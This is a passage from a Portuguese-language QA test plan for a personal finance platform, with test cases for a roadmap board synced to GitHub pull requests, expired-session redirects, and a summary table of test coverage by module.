**Prioridade:** ALTO
**Passos:** Abrir uma Pull Request cujo título ou branch carregue o número da CS. Recarregar o roadmap (aguardar até 60s pelo cache).
**Resultado esperado:** O card sai de Em andamento e aparece em **Revisão**, travado, com o chip `#PR` linkando para a Pull Request. Sem PRs abertas, a coluna exibe "Nenhuma PR aberta".

### RM-05 — Promoção no merge e preservação das anotações
**Prioridade:** ALTO
**Passos:** Mergear a PR do caso anterior. Acompanhar a Action `roadmap-sync` e recarregar o roadmap.
**Resultado esperado:** O card é movido para Concluídas automaticamente, com commit e `#PR` estampados, e cai no grupo **"Em aberto"** (sem versão) até a próxima tag. Se a CS existia apenas no planejamento, o card é **criado** no board do git. Checklist e comentários escritos durante o planejamento continuam visíveis no card concluído, em modo leitura.

### RM-06 — Degradação com o GitHub indisponível
**Prioridade:** MÉDIO
**Passos:** Bloquear o acesso a `api.github.com` (rede offline ou host inválido em `GITHUB_REPO`) e abrir o roadmap.
**Resultado esperado:** O board **abre normalmente** usando o `docs/cs-board.json` do repositório e exibe o aviso âmbar "offline — cópia local, pode estar defasada". As colunas locais seguem funcionando. Não há tela de erro nem 500.

### RM-07 — Grupo "Em aberto" no topo das Concluídas
**Prioridade:** MÉDIO
**Passos:** Observar a coluna Concluídas com cards mergeados e ainda não lançados.
**Resultado esperado:** O grupo "Em aberto" (destaque âmbar, marcado como "não lançado") aparece **acima** das releases já lançadas, expandido por padrão; as versões tagueadas vêm abaixo, da mais nova para a mais antiga.

---

## 24.3 Autenticação — Sessão expirada (CS-49)

### SE-01 — Sessão vencida redireciona para o login
**Prioridade:** ALTO
**Passos:** Autenticar no app, expirar a sessão (revogar em Perfil → Sessões ativas, ou aguardar o vencimento) e executar uma ação que exija autenticação — navegar para o Dashboard e salvar uma transação.
**Resultado esperado:** O usuário é levado à tela de login, **sem** tela de erro ou stack trace. Após autenticar novamente, retorna à rota em que estava. Um `next` apontando para host externo é ignorado (proteção contra open redirect) e o destino cai em `/`.

---

## 25. Resumo de Cobertura

| # | Módulo | Casos | Críticos | Altos | Médios | Baixos |
|---|---|---|---|---|---|---|
| 1 | Autenticação | 21 | 7 | 9 | 4 | 1 |
| 2 | Navegação | 8 | 0 | 3 | 3 | 2 |
| 3 | Transações | 25 | 5 | 9 | 8 | 3 |
| 4 | Orçamento | 11 | 1 | 4 | 6 | 0 |
| 5 | Contas Fixas | 6 | 0 | 1 | 5 | 0 |
| 6 | Metas | 15 | 0 | 7 | 8 | 0 |
| 7 | Projeções | 4 | 0 | 2 | 2 | 0 |
| 8 | Passivos | 10 | 1 | 4 | 5 | 0 |
| 9 | Alertas Financeiros | 12 | 2 | 5 | 5 | 0 |
| 10 | Saúde Financeira | 12 | 0 | 6 | 5 | 1 |
| 11 | Relatórios | 6 | 0 | 2 | 4 | 0 |
| 12 | Reembolsos | 4 | 0 | 1 | 3 | 0 |
| 13 | Tags | 4 | 0 | 2 | 2 | 0 |
| 14 | Instituições | 3 | 0 | 1 | 2 | 0 |
| 15 | Bens e Imóveis | 4 | 0 | 1 | 3 | 0 |
| 16 | Educação | 16 | 4 | 7 | 4 | 1 |
| 17 | Perfil | 5 | 0 | 2 | 3 | 0 |
| 18 | Studio G2 | 41 | 4 | 18 | 14 | 5 |
| 19 | Reembolso Especial (CS-17) | 32 | 8 | 14 | 9 | 1 |
| 20 | Central de Notificações (CS-18/CS-19) | 19 | 5 | 9 | 5 | 0 |
| 21 | Fluxos Transversais E2E | 12 | 4 | 7 | 1 | 0 |
| 22 | Segurança | 25 | 13 | 8 | 3 | 1 |
| 23 | Isolamento Multi-Usuário | 11 | 4 | 6 | 1 | 0 |
| 24 | Componentes Transversais | 8 | 0 | 2 | 3 | 3 |
| **TOTAL** | | **324** | **58** | **139** | **108** | **18** |

### Cobertura por Área

| Área | Cobertura |
|---|---|
| Autenticação (cookie HMAC, sessão, redirect) | 100% |
| CRUD de Transações (avulsa, recorrente, parcelamento) | 100% |
| Orçamento (alocações, progress bars, balanço) | 100% |
| Metas (cobranças, viabilidade, progresso) | 100% |
| Passivos (Modo Recuperação, método avalanche) | 100% |
| Alertas Financeiros (7 tipos, calculados on-the-fly) | 100% |
| Saúde Financeira (4 dimensões, score, gauge) | 100% |
| Educação (quiz, streak, progress, timer) | 100% |
| Studio G2 (Painel, Usuários, Planos, Módulos, Notas, Notificações, Dados, Schema, Docs) | 100% |
| Reembolso Especial CS-17 (fluxo completo, fórmulas, D+5, PDF, lugares) | 100% |
| Central de Notificações CS-18/CS-19 (bell, badge, dedup, broadcast, syncDanger) | 100% |
| Segurança (IDOR, XSS, SQLi, cookie forgery, timing attacks) | 100% |
| Isolamento Multi-Usuário (todas as entidades com userId) | 100% |

---

*Documento gerado em 07/06/2026 · Versão da plataforma: 1.10.0*
*Baseado em análise do Agent Smith v9.0 · Myers · WAHH · Hendrickson · Kaner · Meszaros*
*Para referência técnica: DOCUMENTATION.md · Para features detalhadas: FEATURES.md*
*Delta v1.5.0 → v1.10.0: +95 casos novos (CS-17 Reembolso Especial +32, CS-18/CS-19 Notificações +19, Studio G2 +30, casos transversais +14)*
